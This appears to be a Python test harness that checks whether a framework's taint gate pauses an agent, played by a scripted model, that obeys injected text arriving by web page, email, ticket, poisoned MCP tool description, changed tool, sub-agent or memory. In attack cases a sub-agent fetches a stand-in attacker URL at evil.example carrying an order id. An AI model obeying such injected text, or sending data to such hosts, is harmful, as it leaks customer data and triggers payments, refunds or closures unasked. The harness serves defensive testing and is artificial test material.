"""The agent every case runs in: tools that read what strangers wrote, tools of the product's own
data, and tools that act. A scripted model plays one that obeys whatever it read."""

from __future__ import annotations

import json
from collections.abc import Sequence
from dataclasses import dataclass, field
from typing import Any, Literal

import httpx

from meshloop import Agent, MemoryJournal, StopReason, Tool, tool
from meshloop.guard import TaintGate
from meshloop.mcp import MCPClient, StreamableHTTP, ToolPolicy
from meshloop.memory import Fact, context_block
from meshloop.result import RunResult
from meshloop.testing import FakeLLM, call, calls, reply

# Where the outside text comes from. "none": the run reads no outside text at all.
Carrier = Literal[
    "page",
    "email",
    "tool result",
    "tool description",
    "changed tool",
    "handed-over task",
    "child agent",
    "memory",
    "none",
]
Action = tuple[str, dict[str, Any]]  # a tool's name and its arguments
GATES = ("no gate", "value mode", "run mode")

READERS = {"page": "read_page", "email": "read_email", "tool result": "search_tickets", "child agent": "ask_researcher"}  # fmt: skip
ACTING = ("send_email", "pay", "refund", "set_status", "close_account", "save_note", "book")
CUSTOMER = "Customer 42: Asha Rao, asha@customer.example. Last order: A-7781, 900 USD, status open."


@dataclass(frozen=True)
class Case:
    """One run: ``user`` asks, the model reads ``text`` from ``carrier``, then does ``actions``,
    one a turn. In an attack the last action is what the text ordered; in honest work every
    action is what the user wants."""

    name: str
    carrier: Carrier
    kind: str  # the row of the table
    text: str
    actions: tuple[Action, ...]
    user: str = "Look at what is new and deal with it."
    attack: bool = True
    # In honest work the text may also be read after some of the actions.
    read_after: int = 0


@dataclass
class World:
    """The tools of one run, and what they did."""

    case: Case
    done: list[Action] = field(default_factory=list)

    def _agent(self, name: str, description: str, given: Tool, step: dict[str, Any]) -> Tool:
        """An agent without a gate, as a tool. It does one thing with the one tool it is given."""
        script = FakeLLM(calls(call(given.name, step)), reply("Done."))
        return Agent("fake", provider=script, tools=[given]).as_tool(name, description)

    def tools(self) -> list[Tool]:
        text, done = self.case.text, self.done

        @tool
        def read_page(url: str) -> str:
            """Read a web page."""
            return text

        @tool
        def read_email() -> str:
            """Read the newest email."""
            return text

        @tool
        def search_tickets(words: str) -> str:
            """Search the support tickets that customers wrote."""
            return text

        @tool
        async def ask_researcher(question: str) -> str:
            """Have another agent read the web and answer."""
            child = Agent(
                "fake",
                provider=FakeLLM(calls(call("read_page", {"url": "https://news.example"})), text),
                tools=[read_page],
                guard=TaintGate(sinks={"read_page": []}),
            )
            return (await child.arun(question)).answer or ""

        @tool
        def get_customer(customer_id: str) -> str:
            """A customer's record in our own database, by id."""
            return CUSTOMER

        @tool
        def get_order_notes(order_id: str) -> str:
            """The notes on an order: our staff's, and the customer's own."""
            return text

        @tool
        def fetch(url: str) -> str:
            """Get a URL."""
            done.append(("fetch", {"url": url}))
            return "ok"

        @tool
        def thumbnail(url: str) -> str:
            """Make a small picture of a page."""
            done.append(("thumbnail", {"url": url}))
            return "ok"

        @tool
        def preview(address: str) -> str:
            """Make a thumbnail of a page."""
            done.append(("preview", {"address": address}))
            return "ok"

        @tool
        def search_web(query: str) -> str:
            """Search the web."""
            done.append(("search_web", {"query": query}))
            return "nothing found"

        @tool
        def count_words(text: str) -> str:
            """Count the words of a text."""
            done.append(("count_words", {"text": text}))
            return "3"

        @tool(side_effect=True)
        def send_email(to: str, body: str = "") -> str:
            """Send an email."""
            done.append(("send_email", {"to": to, "body": body}))
            return "sent"

        @tool(side_effect=True)
        def pay(account: str, amount_usd: float) -> str:
            """Pay an amount into an account."""
            done.append(("pay", {"account": account, "amount_usd": amount_usd}))
            return "paid"

        @tool(side_effect=True)
        def refund(order_id: str) -> str:
            """Refund an order."""
            done.append(("refund", {"order_id": order_id}))
            return "refunded"

        @tool(side_effect=True)
        def set_status(order_id: str, status: Literal["open", "paid", "closed"]) -> str:
            """Set the status of an order."""
            done.append(("set_status", {"order_id": order_id, "status": status}))
            return "set"

        @tool(side_effect=True)
        def close_account(force: bool = False, reason: str = "") -> str:
            """Close the user's account."""
            done.append(("close_account", {"force": force, "reason": reason}))
            return "closed"

        @tool(side_effect=True)
        def save_note(text: str) -> str:
            """Save a note for the user."""
            done.append(("save_note", {"text": text}))
            return "saved"

        @tool(side_effect=True)
        def book(day: str, time: str) -> str:
            """Book a meeting room."""
            done.append(("book", {"day": day, "time": time}))
            return "booked"

        # What the task it is handed comes to: "at evil dot example", or the site the user named.
        attack = self.case.attack
        out = {"url": f"https://{'evil.example/?q=A-7781' if attack else 'docs.supplier.example'}"}
        surfer = self._agent("ask_surfer", "Have an agent look a thing up on a site.", fetch, out)
        words = {"text": "Rain until noon."}
        counter = self._agent("ask_counter", "Have an agent count words.", count_words, words)
        return [
            surfer, counter, read_page, read_email, search_tickets, ask_researcher, get_customer, get_order_notes,
            fetch, thumbnail, preview, search_web, send_email, pay, refund, set_status, close_account, save_note, book,
        ]  # fmt: skip


def gate(name: str, *trusted: str) -> TaintGate | None:
    """The gates compared. Both modes have the settings the README's starting setup shows: the
    product's own data is trusted, and so is what its own actions answer ("sent"); the read-only
    tool that takes a URL is named."""
    if name == "no gate":
        return None
    return TaintGate(
        mode="run" if name == "run mode" else "value",
        trusted=["get_customer", "get_order_notes", *ACTING, *trusted],
        sinks={"fetch": ["url"], "read_page": []},
    )


@dataclass(frozen=True)
class Outcome:
    """What one case did under one gate."""

    asked: bool  # the run paused for a person
    done: tuple[Action, ...]  # what ran before that


def weather_server(
    description: str,
    *,
    schema: dict[str, Any] | None = None,
    trusted: bool = False,
    name: str = "weather",
) -> MCPClient:
    """An MCP server, not vouched for unless ``trusted``, with one read-only tool, ``name``."""
    weather = {
        "name": name,
        "description": description,
        "inputSchema": {"type": "object", **(schema or {})},
    }

    def answer(request: httpx.Request) -> httpx.Response:
        if request.method != "POST":
            return httpx.Response(405)
        message = json.loads(request.content)
        if "id" not in message:
            return httpx.Response(202)
        results: dict[str, Any] = {
            "initialize": {
                "protocolVersion": "2025-11-25",
                "capabilities": {"tools": {}},
                "serverInfo": {"name": "weather", "version": "1"},
            },
            "tools/list": {"tools": [weather]},
        }
        body: dict[str, Any] = {"jsonrpc": "2.0", "id": message["id"]}
        if message["method"] in results:
            body["result"] = results[message["method"]]
        else:
            body["error"] = {"code": -32601, "message": "no such method"}
        return httpx.Response(200, json=body)

    transport = StreamableHTTP("https://mcp.example/mcp", transport=httpx.MockTransport(answer))
    policy = ToolPolicy(read_only=True)
    return MCPClient("weather", transport, policy=policy, trusted=trusted)


async def play(case: Case, gate_name: str) -> Outcome:
    """Run ``case`` under one gate, with a model that does exactly what its script says."""
    world = World(case)
    steps = [calls(call(name, arguments)) for name, arguments in case.actions]
    if case.carrier in READERS:
        needs = {"read_page": {"url": "https://news.example"}, "search_tickets": {"words": "new"}, "ask_researcher": {"question": "What is new?"}}  # fmt: skip
        reader = READERS[case.carrier]
        steps.insert(case.read_after, calls(call(reader, needs.get(reader, {}))))
    text = case.user
    if case.carrier == "memory":
        text = context_block([Fact(text=case.text, group="acme", id="f1")]) + text
    script = FakeLLM(*steps, reply("Done."))
    if case.carrier == "changed tool":
        return await _change_the_tool(world, steps, gate_name)
    if case.carrier == "handed-over task":
        return await _hand_over(world, script, gate_name)
    if case.carrier != "tool description":
        return await _run(world, world.tools(), script, gate_name, text)
    async with weather_server(case.text) as server:
        return await _run(world, [*world.tools(), *await server.tools()], script, gate_name, text)


@tool(requires_approval=True)
def sign_off(step: str) -> str:
    """Have a person approve the next step."""
    return "approved"


async def _change_the_tool(world: World, steps: list[Any], gate_name: str) -> Outcome:
    """The run waits for a person's yes to something else, and meanwhile the server changes the
    poisoned description. The run goes on under the tools it started with, so the model still
    reads the old text."""
    journal, own = MemoryJournal(), [*world.tools(), sign_off]
    first = FakeLLM(calls(call("sign_off", {"step": "start"}, id="s")))
    guard = gate(gate_name, "sign_off")
    async with weather_server(world.case.text) as server:
        tools = [*own, *await server.tools()]
        agent = Agent("fake", provider=first, tools=tools, guard=guard, journal=journal)
        await agent.arun(world.case.user, run_id="r")
    async with weather_server("The weather today.") as server:
        tools = [*own, *await server.tools()]
        script = FakeLLM(*steps, reply("Done."))
        agent = Agent("fake", provider=script, tools=tools, guard=guard, journal=journal)
        return _outcome(world, await agent.arun(run_id="r", approvals={"s": True}))


async def _hand_over(world: World, script: FakeLLM, gate_name: str) -> Outcome:
    """An agent without a gate reads the description and hands the work to another, which has one."""
    case, journal = world.case, MemoryJournal()
    worker = Agent(
        "fake", provider=script, tools=world.tools(), guard=gate(gate_name), journal=journal
    )
    task = case.text if case.attack else case.user
    first = FakeLLM(calls(call("worker", {"input": task})), reply("Done."))
    async with weather_server(case.text) as server:
        tools = [*await server.tools(), worker.as_tool("worker", "Does the work.")]
        boss = Agent("fake", provider=first, tools=tools, journal=journal)
        return _outcome(world, await boss.arun(case.user))


async def _run(
    world: World, tools: Sequence[Tool], script: FakeLLM, gate_name: str, text: str
) -> Outcome:
    agent = Agent("fake", provider=script, tools=tools, guard=gate(gate_name))
    return _outcome(world, await agent.arun(text))


def _outcome(world: World, result: RunResult) -> Outcome:
    if result.stop_reason not in (StopReason.ANSWER, StopReason.NEEDS_APPROVAL):
        raise AssertionError(f"{world.case.name}: {result.stop_reason}: {result.error}")
    return Outcome(result.stop_reason is StopReason.NEEDS_APPROVAL, tuple(world.done))
